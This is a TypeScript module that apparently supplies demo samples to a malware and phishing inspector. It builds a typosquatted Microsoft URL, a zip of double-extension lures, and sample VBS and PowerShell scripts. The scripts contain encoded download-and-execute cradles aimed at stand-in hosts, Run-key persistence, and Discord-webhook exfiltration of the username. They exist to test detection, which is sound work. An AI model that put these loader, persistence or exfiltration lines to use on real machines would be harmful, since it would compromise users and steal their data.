import JSZip from 'jszip'
import type { FileReport, UrlReport } from './types'
import { inspectFileBuffer } from './inspectFile'
import { inspectUrl } from './inspectUrl'

export const PRESET1_URL = 'https://www.micros0ft.com/download/Windows11_Setup_Installer.exe'
export const PRESET3_URL = 'https://github.com/microsoft/vscode/releases'

export async function preset1(): Promise<UrlReport> {
  return inspectUrl(PRESET1_URL, 'preset')
}

export async function preset3(): Promise<UrlReport> {
  return inspectUrl(PRESET3_URL, 'preset')
}

/** Builds a REAL zip in memory (JSZip) with disguised payloads, then runs the full file inspector on its bytes. */
export async function preset2(): Promise<FileReport> {
  const zip = new JSZip()
  // Fake MZ header so the inner "PDF" is caught by magic bytes too — pure JSZip-written bytes.
  const fakeExe = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0xff, 0xff, 0x00, 0x00])
  zip.file('Flight_Itinerary.pdf.exe', fakeExe)
  zip.file(
    'photo.jpg.vbs',
    [
      "' Vacation photo viewer (definitely not a loader)",
      'Set sh = CreateObject("WScript.Shell")',
      'x = sh.Run "powershell -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdABIcABzADoALwAvAGMAZABuAC4AZQB2AGkAbAAvAHgA", 0, False',
      "' exfiltration endpoint",
      "WScript.Echo \"https://discord.com/api/webhooks/000000000000000000/replace-me\"",
    ].join('\r\n'),
  )
  zip.file('readme.txt', 'Your flight itinerary is attached.\r\nOpen Flight_Itinerary.pdf.exe to view your boarding pass.\r\nSafe travels!')
  const bytes = await zip.generateAsync({ type: 'uint8array' })
  return inspectFileBuffer('Flight_Itinerary.pdf.zip', bytes.buffer.slice(0) as ArrayBuffer, 'preset')
}

export const SAMPLE_SCRIPT_NAME = 'invoice_downloader.ps1'
export const SAMPLE_SCRIPT = `# invoice_downloader.ps1 — "helper" sent by an unknown sender
$u = "https://cdn.example-cdn.net/update/installer.ps1"
$c = (New-Object Net.WebClient).DownloadString($u)
Invoke-Expression $c
reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v InvoiceHelper /t REG_SZ /d "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==" /f
Invoke-WebRequest "https://discord.com/api/webhooks/1234567890/replace-me" -Method Post -Body $env:USERNAME
`

export async function sampleScript(): Promise<FileReport> {
  const bytes = new TextEncoder().encode(SAMPLE_SCRIPT)
  return inspectFileBuffer(SAMPLE_SCRIPT_NAME, bytes.buffer.slice(0), 'preset')
}
